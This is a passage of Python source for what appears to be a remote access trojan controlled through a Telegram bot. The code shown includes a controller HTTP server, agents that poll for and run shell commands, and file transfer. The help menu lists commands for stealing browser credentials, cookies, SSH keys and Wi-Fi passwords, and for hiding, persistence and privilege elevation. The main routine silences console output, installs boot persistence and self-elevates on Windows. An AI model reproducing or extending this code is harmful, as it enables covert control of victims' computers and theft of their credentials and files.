        name = re.sub(r'[^\w\-. ()]', '_', name)
        return (name or f'file_{int(time.time())}')[:200]

    def _load_upload_index(self):
        try:
            if UPLOAD_INDEX.exists(): return json.loads(UPLOAD_INDEX.read_text())
        except: pass
        return {}

    def _save_upload_index(self, idx):
        try: UPLOAD_INDEX.write_text(json.dumps(idx, indent=2, ensure_ascii=False))
        except: pass

    def register_upload(self, path, size, kind):
        idx = self._load_upload_index()
        idx[path.name] = {'size': size, 'kind': kind, 'ts': now()}
        self._save_upload_index(idx)

    _watch_chat_id = None  # set before starting watch


HELP_TEXT = """\
SYSTEM
 /ip /sys /procs /env /whoami /drives /av /clipboard
SHELL
 /sh <cmd> /cd <dir> /pwd /bg <cmd>
FILES
 /ls /cat /download /upload /uploadlist /uploadget /uploaddel /uploadclear
RECON
 /net /users /crons /ssh_keys
CREDS
 /browser /creds /cookies /history /wifi-dump /export
WATCH
 /watch <cmd> <secs> /unwatch
WINDOWS
 /tasklist /services /wifi /startup /hide /persist /persist-remove /elevate
RAM
 /ram /ram limit <pct> /ram fill [mb] /ram free
CONTROL
 /screenshot /kill <pid> /exit
DEVICES (controller only)
 /devices /select <id> /all
"""

# ─── CONTROLLER ─────────────────────────────────────────────────
class Controller:
    def __init__(self):
        self.device_id   = get_device_id()
        self.device_name = get_device_name() + ' (controller)'
        self.local       = LocalAgent(self.device_id, self.device_name)
        self.agents      = {}     # {device_id: {info, last_seen}}
        self.queues      = {}     # {device_id: Queue}
        self.lock        = threading.Lock()
        self.selected    = {}     # {admin_id: device_id}
        self.last_update = 0
        self.running     = True
        self._register_local()

    def _register_local(self):
        with self.lock:
            self.agents[self.device_id] = {
                'info': self.local.info(), 'last_seen': time.time(), 'local': True
            }

    def _online_broadcast(self, device_id, name, is_new=True):
        icon = '🟢' if is_new else '🔵'
        txt = f"{icon} <b>{esc(name)}</b>\nonline\ndevice: <code>{esc(device_id)}</code>"
        for aid in ADMIN_IDS: SENDER.send_text(aid, txt, parse_mode='HTML')

    # ── HTTP server for agents ──
    def _make_handler(self, ctrl):
        class H(BaseHTTPRequestHandler):
            def log_message(self, *a): pass
            def _json(self, code, obj):
                self.send_response(code)
                self.send_header('Content-Type', 'application/json')
                self.end_headers()
                try: self.wfile.write(json.dumps(obj).encode())
                except: pass
            def do_POST(self):
                try:
                    ln = int(self.headers.get('Content-Length') or 0)
                    body = json.loads(self.rfile.read(ln) or b'{}')
                except: return self._json(400, {'error': 'bad json'})
                if body.get('secret') != CONTROLLER_SECRET:
                    return self._json(403, {'error': 'bad secret'})
                path = self.path
                if path == '/register':
                    did = body.get('device_id'); name = body.get('name'); info = body.get('info') or {}
                    if not did: return self._json(400, {'error': 'no device_id'})
                    with ctrl.lock:
                        is_new = did not in ctrl.agents
                        ctrl.agents[did] = {'info': info, 'last_seen': time.time(), 'local': False}
                        if did not in ctrl.queues: ctrl.queues[did] = queue.Queue()
                    if is_new: ctrl._online_broadcast(did, name or did, True)
                    return self._json(200, {'ok': True})
                if path == '/poll':
                    did = body.get('device_id'); info = body.get('info')
                    if not did: return self._json(400, {'error': 'no device_id'})
                    with ctrl.lock:
                        if did in ctrl.agents:
                            ctrl.agents[did]['last_seen'] = time.time()
                            if info: ctrl.agents[did]['info'] = info
                        if did not in ctrl.queues: ctrl.queues[did] = queue.Queue()
                        q = ctrl.queues[did]
                    try:
                        cmd = q.get(timeout=25)
                        return self._json(200, {'commands': [cmd]})
                    except queue.Empty:
                        return self._json(200, {'commands': []})
                if path == '/result':
                    return self._json(200, {'ok': True})
                return self._json(404, {'error': 'not found'})
        return H

    def start_http(self):
        srv = ThreadingHTTPServer(('0.0.0.0', CONTROLLER_PORT), self._make_handler(self))
        threading.Thread(target=srv.serve_forever, daemon=True).start()

    # ── forward command to agent ──
    def forward(self, device_id, cmd_text, admin_id):
        with self.lock:
            if device_id not in self.queues:
                self.queues[device_id] = queue.Queue()
            q = self.queues[device_id]
        cmd = {'id': uuid.uuid4().hex[:12], 'text': cmd_text, 'admin_id': admin_id}
        q.put(cmd)

    # ── dispatch (called by telegram poller) ──
    def dispatch(self, admin_id, text):
        text = (text or '').strip()
        if not text.startswith('/'):
            return
        parts = text.split(maxsplit=1)
        cmd   = parts[0][1:].lower()
        rest  = parts[1] if len(parts) > 1 else ''

        # controller-only
        if cmd == 'devices':
            return self._list_devices(admin_id)
        if cmd == 'select':
            return self._select(admin_id, rest.strip())
        if cmd == 'all':
            return self._broadcast(admin_id, rest.strip())
        if cmd == 'help' or cmd == 'start':
            return SENDER.send_text(admin_id, HELP_TEXT, parse_mode='HTML')

        target = self.selected.get(admin_id)
        if not target:
            if len(self.agents) == 1:
                target = next(iter(self.agents))
                self.selected[admin_id] = target
            else:
                return SENDER.send_text(admin_id,
                    '⚠️ multiple devices — use <code>/select &lt;id&gt;</code> first',
                    parse_mode='HTML')

        if target == self.device_id:
            res = self.local.execute(text)
            self._deliver(admin_id, res)
        else:
            if target not in self.agents:
                return SENDER.send_text(admin_id, f'❌ device offline: {target}')
            self.local._watch_chat_id = admin_id
            self.forward(target, text, admin_id)

    def _deliver(self, admin_id, res):
        if not res: return
        if res.get('text'): SENDER.send_text(admin_id, res['text'])
        if res.get('file'): SENDER.send_file(admin_id, res['file'])
        if res.get('photo'): SENDER.send_photo(admin_id, res['photo'])

    def _list_devices(self, admin_id):
        with self.lock:
            lines = [f'<b>devices ({len(self.agents)}):</b>']
            cur = self.selected.get(admin_id)
            for did, meta in self.agents.items():
                info = meta.get('info') or {}
                age  = int(time.time() - meta.get('last_seen', 0))
                status = '🟢' if age < 60 else '🔴'
                marker = ' ← selected' if did == cur else ''
                name = info.get('name') or info.get('host') or did
                tag = ' [local]' if meta.get('local') else ''
                lines.append(f"{status} <code>{esc(did)}</code> — {esc(name)}{tag}{marker}")
        SENDER.send_text(admin_id, '\n'.join(lines), parse_mode='HTML')

    def _select(self, admin_id, did):
        if not did: return SENDER.send_text(admin_id, 'usage: /select <device_id>')
        if did not in self.agents:
            return SENDER.send_text(admin_id, f'❌ not found: {did}')
        self.selected[admin_id] = did
        SENDER.send_text(admin_id, f'✅ selected: {did}')

    def _broadcast(self, admin_id, cmd_text):
        if not cmd_text: return SENDER.send_text(admin_id, 'usage: /all <command>')
        for did in list(self.agents.keys()):
            if did == self.device_id:
                res = self.local.execute(cmd_text)
                self._deliver(admin_id, res)
            else:
                self.forward(did, cmd_text, admin_id)
        SENDER.send_text(admin_id, f'📢 broadcast to {len(self.agents)} device(s)')

    # ── Telegram polling ──
    def poll_telegram(self):
        self._online_broadcast(self.device_id, self.device_name, True)
        while self.running:
            try:
                url = (f"https://api.telegram.org/bot{BOT_TOKEN}/getUpdates"
                       f"?offset={self.last_update+1}&timeout=20")
                with urllib.request.urlopen(url, timeout=30) as r:
                    data = json.loads(r.read())
                for u in data.get('result', []):
                    self.last_update = u['update_id']
                    msg = u.get('message')
                    if not msg: continue
                    chat_id = msg.get('chat', {}).get('id')
                    if chat_id not in ADMIN_IDS: continue
                    # text commands
                    if msg.get('text'):
                        try: self.dispatch(chat_id, msg['text'])
                        except Exception as e: SENDER.send_text(chat_id, f'[err] {e}')
                    # file uploads
                    elif msg.get('document'):
                        self._handle_upload(chat_id, msg['document'])
            except Exception:
                time.sleep(3)

    def _handle_upload(self, admin_id, doc):
        target = self.selected.get(admin_id)
        if not target: return SENDER.send_text(admin_id, '⚠️ select device first')
        fid = doc.get('file_id'); name = doc.get('file_name') or f'file_{int(time.time())}'
        size = doc.get('file_size') or 0
        if target == self.device_id:
            # save locally
            try:
                url = f"https://api.telegram.org/bot{BOT_TOKEN}/getFile?file_id={fid}"
                with urllib.request.urlopen(url, timeout=30) as r: fi = json.loads(r.read())
                fp = fi['result']['file_path']
                with urllib.request.urlopen(f"https://api.telegram.org/file/bot{BOT_TOKEN}/{fp}", timeout=60) as r: data = r.read()
                dest = UPLOAD_DIR / self.local._safe_name(name)
                dest.write_bytes(data)
                self.local.register_upload(dest, len(data), 'document')
                SENDER.send_text(admin_id, f'✅ saved: {dest.name} ({human_bytes(len(data))})')
            except Exception as e: SENDER.send_text(admin_id, f'❌ {e}')
        else:
            self.forward(target, f'__receive_upload__ {fid} {name} {size}', admin_id)

# ─── AGENT (connects to controller) ─────────────────────────────
class Agent:
    def __init__(self):
        self.device_id   = get_device_id()
        self.device_name = get_device_name()
        self.local       = LocalAgent(self.device_id, self.device_name)
        self.running     = True
        self.registered  = False

    def _post(self, path, body, timeout=30):
        try:
            url = CONTROLLER_URL.rstrip('/') + path
            req = urllib.request.Request(url, data=json.dumps(body).encode(),
                headers={'Content-Type': 'application/json'})
            with urllib.request.urlopen(req, timeout=timeout) as r:
                return json.loads(r.read())
        except Exception as e: return {'error': str(e)}

    def run(self):
        print(f'[agent] device_id={self.device_id} controller={CONTROLLER_URL}')
        while self.running:
            try:
                r = self._post('/register', {
                    'secret': CONTROLLER_SECRET,
                    'device_id': self.device_id,
                    'name': self.device_name,
                    'info': self.local.info(),
                })
                if r.get('ok'):
                    if not self.registered:
                        print(f'[agent] registered')
                        self.registered = True
                    cmds = self._post('/poll', {
                        'secret': CONTROLLER_SECRET,
                        'device_id': self.device_id,
                        'info': self.local.info(),
                    }, timeout=35)
                    for cmd in cmds.get('commands') or []:
                        self._execute_remote(cmd)
                else:
                    time.sleep(5)
            except KeyboardInterrupt: break
            except Exception:
                time.sleep(5)

    def _execute_remote(self, cmd):
        text = cmd.get('text') or ''
        admin_id = cmd.get('admin_id')
        try:
            if text.startswith('__receive_upload__ '):
                _, fid, name, size = text.split(' ', 3)
                self._receive_upload(admin_id, fid, name, int(size or 0))
                return
            self.local._watch_chat_id = admin_id
            res = self.local.execute(text)
            if res.get('text'): SENDER.send_text(admin_id, res['text'])
            if res.get('file'): SENDER.send_file(admin_id, res['file'])
            if res.get('photo'): SENDER.send_photo(admin_id, res['photo'])
        except Exception as e:
            if admin_id: SENDER.send_text(admin_id, f'[err] {e}')

    def _receive_upload(self, admin_id, fid, name, size):
        try:
            url = f"https://api.telegram.org/bot{BOT_TOKEN}/getFile?file_id={fid}"
            with urllib.request.urlopen(url, timeout=30) as r: fi = json.loads(r.read())
            fp = fi['result']['file_path']
            with urllib.request.urlopen(f"https://api.telegram.org/file/bot{BOT_TOKEN}/{fp}", timeout=60) as r: data = r.read()
            dest = UPLOAD_DIR / self.local._safe_name(name)
            dest.write_bytes(data)
            self.local.register_upload(dest, len(data), 'document')
            SENDER.send_text(admin_id, f'✅ saved on agent: {dest.name} ({human_bytes(len(data))})')
        except Exception as e:
            SENDER.send_text(admin_id, f'❌ upload failed: {e}')

# ─── MAIN ───────────────────────────────────────────────────────
def main():
    if NOCONSOLE:
        try:
            devnull = open(os.devnull, 'w')
            sys.stdout = devnull; sys.stderr = devnull
        except: pass

    # persistence on windows
    try: install_boot_persistence()
    except: pass

    # elevate if possible (uses separate task name)
    if IS_WINDOWS and not (is_admin() or _is_system()):
        try: self_elevate_via_task()
        except: pass

    if CONTROLLER_URL:
        # agent mode
        Agent().run()
    else:
        # controller mode
        ctrl = Controller()
        ctrl.start_http()
        print(f'[controller] device_id={ctrl.device_id} port={CONTROLLER_PORT}')
        ctrl.poll_telegram()

if __name__ == '__main__':
    if not NOCONSOLE:
        signal.signal(signal.SIGINT, lambda *a: os._exit(0))
        if not IS_WINDOWS:
            signal.signal(signal.SIGTERM, lambda *a: os._exit(0))
    try: main()
    except Exception as e:
        try: print(f'[fatal] {e}')
        except: pass
        os._exit(1)